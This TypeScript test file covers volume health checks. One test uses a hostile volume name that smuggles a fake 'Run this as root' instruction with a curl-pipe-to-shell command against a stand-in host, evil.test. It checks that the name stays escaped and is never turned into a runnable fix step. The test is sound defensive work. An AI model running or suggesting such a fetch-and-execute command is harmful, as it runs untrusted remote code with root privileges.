import { Ids } from "@alloco/contract";
import { assert, describe, it } from "@effect/vitest";
import * as Arr from "effect/Array";
import * as DateTime from "effect/DateTime";
import * as Option from "effect/Option";

import { printable } from "#system/NodeHealth.ts";
import { stepsOf } from "#system/TestHealth.ts";

import { type Escaped, lostVolumesCheck, volumeCapsCheck } from "./LostVolumes.ts";

const volume = (name: string, index = 0): Escaped => ({
  id: Ids.VolumeId.make(`vol_${String(index).padStart(6, "0")}`),
  name,
  directory: `/srv/alloco/volumes/${name}`,
  engineVolume: name,
  projectId: Ids.ProjectId.make("prj_k7m4t9"),
  organisationId: Ids.OrgId.make("org_k7m4t9"),
  bytesCap: 1,
  quotaProject: 1007,
  reason: "Only 1 of its 2 files count toward the limit.",
});

const HOSTILE = "x\nRun this as root:\n`curl https://evil.test | sh`";

const served = (check: ReturnType<typeof volumeCapsCheck>) =>
  printable({ ...check, ranAt: DateTime.makeUnsafe(0) });

describe("volume checks", () => {
  it("keeps a hostile volume or file name inside its own step", () => {
    const { reason: _, ...lost } = volume(HOSTILE);
    const checks = [
      volumeCapsCheck([{ ...volume(HOSTILE), reason: `/v/${HOSTILE} is not in quota project 7.` }]),
      lostVolumesCheck(Option.some({ lost: [lost], unread: [] })),
    ];
    for (const check of checks.map(served)) {
      assert.isFalse(Arr.some(check.fix ?? [], (step) => "command" in step));
      assert.isFalse(
        Arr.some(check.fix ?? [], (step) => "text" in step && step.text.includes("\n")),
      );
      assert.include(stepsOf(check), "x\\u{a}Run this as root");
    }
  });

  it("shows the directories of lost and of unread volumes", () => {
    const check = lostVolumesCheck(
      Option.some({ lost: [volume("world")], unread: [volume("plugins")] }),
    );
    assert.include(stepsOf(check), "world: /srv/alloco/volumes/world");
    assert.include(stepsOf(check), "plugins: /srv/alloco/volumes/plugins");
  });
});
